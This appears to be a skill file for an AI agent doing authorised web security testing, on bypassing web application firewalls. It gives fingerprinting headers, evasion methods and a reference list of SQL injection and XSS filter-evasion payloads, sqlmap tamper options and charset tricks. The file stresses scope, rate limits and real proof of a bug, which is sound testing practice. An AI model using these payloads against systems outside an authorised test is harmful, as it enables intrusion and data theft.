---
name: waf-bypass
description: "WAF bypass techniques. Use when a web application firewall blocks payloads and you need evasions."
metadata:
  user-invocable: "true"
---

# WAF bypass

A filter in front is no finding, and passing it isn't either: first the bug, then the way past.

Find out what it is
1. Is it the filter? The same request with a harmless value passes; the other gets a block page, a 403 or 406 that the app
   itself never shows. Who: cf-ray and Server: cloudflare, incap_ses (Imperva), x-sucuri-id, aws-waf-token, AkamaiGHost.
   Blocked for speed and not for the text? Then wait and go slower.
2. Find the one thing it hates: halve the payload until it passes, then add pieces again. Change one thing at a time.

Get past it
1. Say it differently, as the place where it lands allows:
   SQL: /**/ or %0a for a space, brackets for none, another function, JSON operators. HTML: another tag and event, no space:
   <svg/onload=...>. Shell: ${IFS}, quotes inside words, another program. Path: %2e, ..;/, a double slash.
2. An encoding that the app undoes after the filter (encoding-transformations): twice encoded, \u0027 in JSON, wide letters.
3. Another place for the same input: body for address, JSON for form, multipart, the name twice (parameter-pollution), another
   method, /v1/, the mobile API, GraphQL. Filters often read only what the Content-Type says.
4. Is the body read only up to a size? Harmless filler before the payload: 8, 16, 64, 128 KB. AWS reads 8 or 16 KB unless it was
   set higher. Few requests.
5. The server behind it, without the filter: only if its address is in scope (virtual-hosts).
Each try is logged and may block the user's address: slowly, and stop after a ban. A challenge page stops curl, not a browser: use
crawl, or ask the program to let your address through.

Proof
- The bug's own proof, through the filter. Name the filter and the change in one line.

Do not report
- A payload that passes and then does nothing. A missing or weak filter alone. A server address alone.

## Reference

SQL
```
'/**/UNION/**/SELECT/**/1,2-- -        'UNION(SELECT(1),(2))-- -        %27%0aUNION%0aSELECT%0a1,2--%20-
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -                       MySQL
' OR '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb-- -            PostgreSQL
```
sqlmap: --tamper=space2comment,between,randomcase (one at a time; see what each changes with -v 3).

XSS
```
<details open ontoggle=alert(1)>
<svg/onload=window['al'+'ert'](1)>
<script>al\u0065rt(1)</script>
<a href="javas&#99;ript:alert(1)">x</a>
<style>@keyframes x{}</style><b style="animation-name:x" onanimationend="alert(1)"></b>
```
Requests
```
Content-Type: application/json   for a form field, or the other way round, if the app takes both
filename="..."                   a payload in a multipart file's name, if the app uses it
Content-Encoding: gzip           a packed body, if the app unpacks it
```
Which filter: [wafw00f](https://github.com/EnableSecurity/wafw00f).

## Also: charset, Java's lost byte
- Content-Type: application/x-www-form-urlencoded; charset=ibm037 with a body really written that way: ASP.NET and some Java read it, the filter sees noise.
- Java code that casts char to byte keeps the low 8 bits: U+962E becomes ".", U+4E2F "/", U+966A "j". Seen in Tomcat's filename*=UTF-8''... . Compare one letter with its plain form first.
